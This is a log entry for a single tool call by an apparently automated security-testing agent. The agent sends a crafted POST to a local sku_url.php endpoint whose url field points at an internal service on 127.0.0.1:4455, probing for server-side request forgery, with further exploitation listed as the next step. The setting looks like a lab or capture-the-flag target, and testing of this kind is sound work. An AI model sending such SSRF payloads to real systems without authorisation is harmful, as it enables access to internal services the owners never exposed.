# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_url.php forwards POST body to internal /sku_process when using raw packet mode with proper Content-Type and body encoding","directly_call_identifier":"reassess_ssrf_sku_process_post_body_forward","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process\u0026sku=test123\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"reassess_ssrf_exploit","op":"doing"},{"id":"test_business_logic_flaws","op":"doing"}]}
```

